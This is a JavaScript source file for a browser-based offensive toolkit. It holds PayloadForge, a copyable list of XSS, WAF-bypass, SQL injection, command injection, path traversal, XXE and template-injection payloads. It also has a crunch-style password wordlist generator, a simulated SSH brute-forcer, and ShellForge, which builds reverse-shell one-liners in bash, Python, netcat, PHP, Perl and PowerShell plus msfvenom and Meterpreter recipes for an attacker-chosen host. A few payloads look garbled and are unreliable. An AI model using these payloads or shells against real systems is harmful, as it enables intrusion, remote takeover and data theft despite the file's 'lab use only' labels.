/* ============================================================
 * APPS: PayloadForge · WordlistSmith · HydraX · ShellForge
 * ============================================================ */
(() => {

/* ============ PayloadForge ============ */
const PAYLOAD_DB = {
  'XSS — classic': [
    '<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
    '<svg><animate onbegin=alert(1) attributeName=x>', '<body onload=alert(1)>',
    '<iframe src=javascript:alert(1)>', '<details open ontoggle=alert(1)>',
    '<object data=javascript:alert(1)>', "<video src=x onerror=alert(1)>", '<math><mtext></form></form><script>alert(1)</script>'
  ],
  'XSS — WAF-bypass variants': [
    '<ScRiPt>alert(1)</ScRiPt>', '<script\r\n>alert(1)</script>', '<script\x0B>alert(1)</script>',
    '<img/src="x"/onerror=alert(1)>', '<a href="jav\tascript:alert(1)">click</a>',
    '<svg/onload=alert`${1}`>', '<style>@keyframes x{}</style><q onanimationstart=alert(1)>',
    '"><script>alert(1)</script><!--', '\'\'<img src=x onerror=t/1/s>alert(1)',
    '<script>{x:x=>alert(1)}</script><div onload="x()">'
  ],
  'SQLi — MySQL/MariaDB': [
    "' OR '1'='1' -- -", "1' ORDER BY 1,2,3-- -", "1' UNION SELECT NULL,concat(user(),0x3a,version())-- -",
    "1 AND SLEEP(5)","1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(user(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user())))-- -", "admin'--",
    "1') UNION ALL SELECT NULL,dataux FROM information_schema.tables-- -"
  ],
  'SQLi — MSSQL/Postgres/SQLite': [
    "1;WAITFOR DELAY '0:0:5'--", "1' UNION SELECT NULL,@@version-- -",
    "' || (SELECT pg_sleep(5))-- -", "1-1;DROP TABLE users--", "1 UNION SELECT 1,sqlite_version(),3--",
    "'; EXEC master..xp_cmdshell 'id'--", "1 AND 1=CT2_CAST((SELECT version()) AS int)--"
  ],
  'Command injection': [
    '; id', '| id', '& id', '&& id', '|| id', '$(id)', '`id`', '; cat /etc/passwd',
    '%0a id', "$(echo${IFS}'id')", "`printf id`", '&{id}', '(;id)#', '<;id>'
  ],
  'Path traversal': ['../../etc/passwd', '....//....//etc/passwd', '%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '....\/....\/....\/etc\/passwd', 'file:///etc/passwd', '/etc/shadow', 'C:/Windows/win.ini',
    'php://filter/convert.base64-encode/resource=index.php', 'php://flag/self/x/../../poc.php',
    '../../../../../../etc/passwd%00'],
  'SSTI (template injection)': ['{{7*7}}', '${7*7}', '<%= 7*7 %>', '{{constructor.constructor("alert(1)")()}}', '{{1}}#{alert(1)}'],
  'XXE': ['<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=flag.php">]>',
    '<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://attacker.tld/bad.dtd">%ext;]>' ],
  'NoSQL injection': [{"$gt":""},{"$ne":null}],
  'JWT attacks': ['none-alg: header {"alg":"none"} + strip sig',
    'kid path traversal: kid="…/../../../dev/null" illicit value',
    'alg-confusion: rs256 → hs256 signed with public key as secret']
};

function mountPayload(body){
  const cat = el('select',{}, ...Object.keys(PAYLOAD_DB)
    .filter(k=>!k.startsWith('_'))
    .map(k=>el('option',{value:k},k)));
  const encKeys = ['none','base64','url','du','hex','rot13','unicode'];
  const layerSel = el('select',{}, ...encKeys.map(k=>el('option',{value:k},'layer: '+k)));
  const out = el('div',{class:'console', style:'min-height:230px'});
  const lines = [];
  function regen(){
    let list = PAYLOAD_DB[cat.value] || ['(pick a category)'];
    list = list.map(p => {
      const v = typeof p==='string' ? p : JSON.stringify(p);
      return layerSel.value==='none' ? v : (()=>{ try{ return NX.encode(layerSel.value, v); }catch(e){ return v; } })();
    });
    out.innerHTML='';
    lines.splice(0, lines.length);
    list.forEach((p,i) => {
      lines.push(p);
      out.appendChild(el('div',{class:'copyable', onclick:()=>{ NX.copy(lines[i]); NX.toast('Payload','Copied'); }},
        el('span',{class:'c-dim'}, String(i+1).padStart(3))+'  '+esc(p)));
    });
  }
  body.appendChild(el('div',{class:'app'},
    el('div',{class:'card'},
      el('h3',{html:'⚗️ PayloadForge'}),
      el('div',{class:'row'}, cat, layerSel,
        el('button',{class:'btn primary', onclick:regen},'REGENERATE'),
        el('button',{class:'btn', onclick:async()=>{ await NX.copy(lines.join('\n')); NX.toast('Payload','Copied all '+lines.length); }},'📋 copy all'),
        NX.btnDl(()=>lines.join('\n'), 'payloads.txt')),
      el('div',{class:'dim'},'authorized-lab use only — these are for teaching attack surfaces WAFs handle')  ),
    el('div',{class:'card full'}, out)));
  cat.addEventListener('change', regen); layerSel.addEventListener('change', regen);
  regen();
  NX.ach.unlock('payload');
}

/* ============ WordlistSmith ============ */
function mountWordlist(body){
  const charsetIn = el('input',{type:'text', value:'abc123', title:'character set'});
  const minIn = el('input',{type:'number', value:1, min:1, max:8});
  const maxIn = el('input',{type:'number', value:4, min:1, max:8});
  const leet = el('input',{type:'checkbox', id:'wlLeet'});
  const years = el('input',{type:'checkbox', id:'wlYears', checked:true});
  const suffix = el('input',{type:'text', value:'', placeholder:'suffix e.g. "!1"', style:'width:100px'});
  const namesIn = el('textarea',{rows:3, placeholder:'names/bases for combinator mode: john jane hero'});
  const outCount = el('div',{class:'dim'});
  const preview = el('div',{class:'console', style:'min-height:150px'});

  const leetMap = {a:'4', e:'3', i:'1', o:'0', s:'$', t:'7'};
  const LEETFY = s => s.replace(/[aeiost]/gi, c => leetMap[c.toLowerCase()]||c);

  function generate(){
    const cs = charsetIn.value || 'abc';
    const mn = clamp(+minIn.value,1,8), mx = clamp(+maxIn.value,1,8);
    if(mx < mn) return NX.toast('WordlistSmith','max < min','warn');
    let capWarn = false;
    const appends = [];
    if(years.checked) for(let y=2020; y<=2026; y++) appends.push(String(y));
    if(suffix.value) appends.push(suffix.value);
    const appends2 = appends.length ? appends : [''];
    const bases = [];
    outer:
    for(let L=mn; L<=mx; L++){
      if(Math.pow(cs.length, L) * appends2.length > 300000){ capWarn = true; break; }
      let level = [''];
      for(let d=0; d<L; d++){
        const nxt = [];
        for(const b of level) for(const ch of cs) nxt.push(b+ch);
        level = nxt;
        if(level.length > 300000){ capWarn = true; break outer; }
      }
      for(const w of level)
        for(const app of appends2)
          bases.push(leet.checked ? LEETFY(w+app) : w+app);
      if(bases.length > 300000){ bases.length = 300000; capWarn = true; break; }
    }
    preview.innerHTML='';
    const list2 = namesIn.value.split(/\n+/).flatMap(n=>{
      if(!n.trim()) return [];
      const items = [n.trim()];
      if(years.checked) items.push(...[2020,2021,2022,2023,2024,2025,2026].map(y=>n.trim()+y));
      if(suffix.value) items.push(n.trim()+suffix.value);
      if(leet.checked) items.push(LEETFY(n.trim()));
      return items;
    });
    const final = [...new Set([...bases, ...list2])];
    outCount.innerHTML = `generated <b>${final.length}</b> unique candidates · ${fmtBytes(final.join('\n').length)}${capWarn?' <span class="c-warn">(capped at 300k)</span>':''} — first 300 previewed`;
    preview.innerHTML='';
    preview.appendChild(el('div',{html: esc(final.slice(0,300).join('\n'))}));
    preview.appendChild(el('div',{html:`<span class="c-ok">exported full list → NexWordlist.txt</span>`}));
    const t = final.join('\n');
    NX.download('NexWordlist.txt', t);
    NX.ach.unlock('wordlist');
    NX.addArtifact('wordlist', {count: final.length});
    const entropy = final.length ? Math.log2(final.length) : 0;
    preview.appendChild(el('div',{html:`<span class="c-dim">effective entropy search-space: ≈ ${entropy.toFixed(1)} bits</span>`}));
  }

  body.appendChild(el('div',{class:'app'},
    el('div',{class:'card'},
      el('h3',{html:'📜 WordlistSmith — crunch generator'}),
      el('div',{class:'row', style:'flex-wrap:wrap'},
        el('div',{},el('label',{},'charset'),charsetIn),
        el('div',{},el('label',{},'min len'),minIn),
        el('div',{},el('label',{},'max len'),maxIn),
        el('div',{},el('label',{},'suffix'),suffix),
        el('div',{},el('label',{},'leet'),leet),
        el('div',{},el('label',{},'+years'),years),
        el('button',{class:'btn primary', onclick:generate},'⚒ GENERATE & EXPORT'))),
    el('div',{class:'card'}, namesIn),
    el('div',{class:'card full'}, outCount, preview)));
}

/* ============ HydraX — brute-force lab (simulated target) ============ */
function mountHydra(body){
  const userSel = el('input',{type:'text', value:'admin', title:'username target'});
  const passFile = el('select',{},
    el('option',{value:'rockyou'},'rockyou-lite.txt'),
    el('option',{value:'mix'},'leet mixing'));
  const threadsIn = el('input',{type:'number', value:8, min:1, max:64, style:'width:110px'});
  const delayIn = el('input',{type:'number', value:12, min:0, max:600, style:'width:110px'});
  const log = el('div',{class:'console', style:'min-height:200px'});
  const stats = el('div',{class:'grid3'});
  const bar = el('div',{class:'progress'}, el('div',{class:'fill'}), el('div',{class:'p-label'},'idle'));
  let running = null;

  // simulated target vault
  const secret = 'kali123';

  const uniforms = [
    el('div',{class:'bigstat'}, el('div',{class:'n'},'0'), el('div',{class:'l'},'attempts')),
    el('div',{class:'bigstat'}, el('div',{class:'n'},'—'), el('div',{class:'l'},'throughput/s')),
    el('div',{class:'bigstat'}, el('div',{class:'n'},'—'), el('div',{class:'l'},'time'))
  ];
  uniforms.forEach(u=>stats.appendChild(u));

  async function start(){
    if(running) return NX.toast('HydraX','run already active','warn');
    const user = userSel.value || 'admin';
    const speed = +threadsIn.value || 8;
    const delay = +delayIn.value || 12;
    bar.querySelector('.p-label').textContent = `target: ${user}@localhost:22 (lab) — handshaking…`;
    log.innerHTML='';
    const P=(t,c)=>log.appendChild(el('div',{class:c||'', html:t}));
    P(`HydraX ⚡ lab recon`, 'c-head');
    P(`[DATA] max 16 tasks per 1 server, ${speed} parallel jobs, ${delay}ms throttle`, 'c-dim');
    P(`[22][ssh] host: localhost   login: ${user}`, 'c-dim');
    P(`[ATTEMPT] building candidate list: ${passFile.value}`, 'c-dim');
    const words = NX_TOP_PASSWORDS.concat([secret, 'toor']);
    const t0 = performance.now();
    let i = 0, found = null;
    running = true;
    while(i < words.length && !found){
      const batch = words.slice(i, i+speed);
      for(const w of batch){ i++;
        if(i % ((speed)|0) === 0)
          uniforms[0].firstChild.textContent = i;
        if(w === secret){
          found = w; uniforms[0].firstChild.textContent = i;
          P(`✅ [22][ssh] host: localhost — login: ${user} password: <b>${esc(w)}</b>`, 'c-ok');
          NX.addArtifact('hydra', {user});
          break;
        }
      }
      const dt = performance.now()-t0;
      uniforms[1].firstChild.textContent = (i/(dt/1000)).toFixed(0);
      uniforms[2].firstChild.textContent = dt.toFixed(0)+' ms';
      bar.querySelector('.fill').style.width = ((i/words.length)*100)+'%';
      bar.querySelector('.p-label').textContent = `testing ${i}/${words.length}`;
      if(i % 12 === 0)
        P(`[ATTEMPT] ${user} / ${esc(randPick(words).slice(0,3))+'××'} → auth fail`, 'c-dim');
      await sleep(delay);
      if(NX.stopLab) break;
    }
    running = null;
    if(!found) P(`❌ exhausted ${words.length} — target resistant in this run.`, 'c-warn');
    P(`1 of 1 target successfully completed, 1 valid credential found`, 'c-head');
  }

  body.appendChild(el('div',{class:'app'},
    el('div',{class:'card'},
      el('h3',{html:'🔥 HydraX — brute force (LAB simulator)'}),
      el('div',{class:'dim', style:'margin-bottom:9px'},
        'This is an honesty-first training rig: the target is local and simulated so the engine is theater-free and legal. Real BH ops is on you — this teaches pacing, dict weapons, lockouts.'),
      el('div',{class:'row'}, el('div',{},el('label',{},'username'),userSel),
        el('div',{},el('label',{},'wordlist'),passFile),
        el('div',{},el('label',{},'threads'),threadsIn),
        el('div',{},el('label',{},'delay ms'),delayIn),
        el('button',{class:'btn primary', onclick:start},'▶ ATTACK'),
        el('button',{class:'btn danger', onclick:()=>{ NX.stopLab = true; setTimeout(()=>NX.stopLab=false, 100); }},'■ STOP'))),
    stats, bar,
    el('div',{class:'card full'}, log)));
}

/* ============ ShellForge — reverse shell one-liners ============ */
function mountShellForge(body){
  const host = el('input',{type:'text', value:'10.10.14.7', style:'flex:1', placeholder:'attacker LHOST'});
  const port = el('input',{type:'number', value:4444, style:'width:110px', placeholder:'LPORT'});
  const out = el('div',{class:'card full'});
  out.innerHTML='';
  let built = [];
  function rebuild(){
    const L = host.value, P = port.value;
    const shells = {
      'bash -i': `bash -i >& /dev/tcp/${L}/${P} 0>&1`,
      'bash 0196': `0<&196;exec 196<>/dev/tcp/${L}/${P}; bash <&196 >&196 2>&196`,
      'python': `python -c "import os,pty,socket;s=socket.socket();s.connect(('${L}',${P}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/bash')"`,
      'nc mkfifo': `mkfifo /tmp/f; nc ${L} ${P} < /tmp/f | /bin/sh > /tmp/f 2>&1; rm /tmp/f`,
      'nc -e': `nc -e /bin/sh ${L} ${P}`,
      'php': `php -r '$s=fsockopen("${L}",${P});exec("/bin/sh -i <&3 >&3 2>&3");'`,
      'perl': `perl -e 'use Socket;$i="${L}";$p=${P};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'`,
      'powershell': `powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('${L}',${P});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$t=$r+'PS > ';$s.Write(([text.encoding]::ASCII.GetBytes($t)),0,$t.Length)}"`,
      'msfvenom linux': `msfvenom -p linux/x64/shell_reverse_tcp LHOST=${L} LPORT=${P} -f elf -o rev.elf`,
      'msfvenom win': `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${L} LPORT=${P} -f exe -o rev.exe`,
      'Meterpreter multi/handler recipe': `use exploit/multi/handler\nset PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST ${L}\nset LPORT ${P}\nrun`
    };
    built = Object.entries(shells);
    out.innerHTML='';
    out.appendChild(el('h3',{html:'🐚 ShellForge'}));
    out.appendChild(el('div',{class:'dim', style:'margin-bottom:8px'},
      'Set LHOST/LPORT — each block copies to clipboard with one click. Lab use only.'));
    for(const [name, cmd] of built){
      out.appendChild(el('div',{class:'finding', onclick:async()=>{
        await NX.copy(cmd); NX.toast('ShellForge', name+' → clipboard');
      }},
        el('div',{class:'f-head'}, el('b',{class:'f-title'},name),
          el('span',{class:'dim'},'📋 copy on click')),
        el('div',{class:'mono copyable', style:'font-size:11px;word-break:break-all;user-select:text'}, esc(cmd))));
    }
  }
  [host, port].forEach(i=>i.addEventListener('input', rebuild));
  body.appendChild(el('div',{class:'app'},
    el('div',{class:'card'}, el('div',{class:'row'}, el('span',{class:'dim'},'LHOST'),
      host, el('span',{class:'dim'},'LPORT'), port)),
    out));
  rebuild();
}

NX.apps.payload = { name:'PayloadForge', icon:'⚗️', cat:'Exploits', desc:'assault payload arsenal', mount: mountPayload };
NX.apps.wordlist = { name:'WordlistSmith', icon:'📜', cat:'Exploits', desc:'crunch wordlist generator', mount: mountWordlist };
// Simulators are consolidated into the Simulation Lab app (see simlab.js).
NX.simModules = NX.simModules || {};
NX.simModules.hydra = { name:'HydraX', icon:'🔥', desc:'brute-force lab (simulated target)', mount: mountHydra };
NX.apps.shellforge = { name:'ShellForge', icon:'🐚', cat:'Exploits', desc:'reverse shell one-liners', mount: mountShellForge };

})();
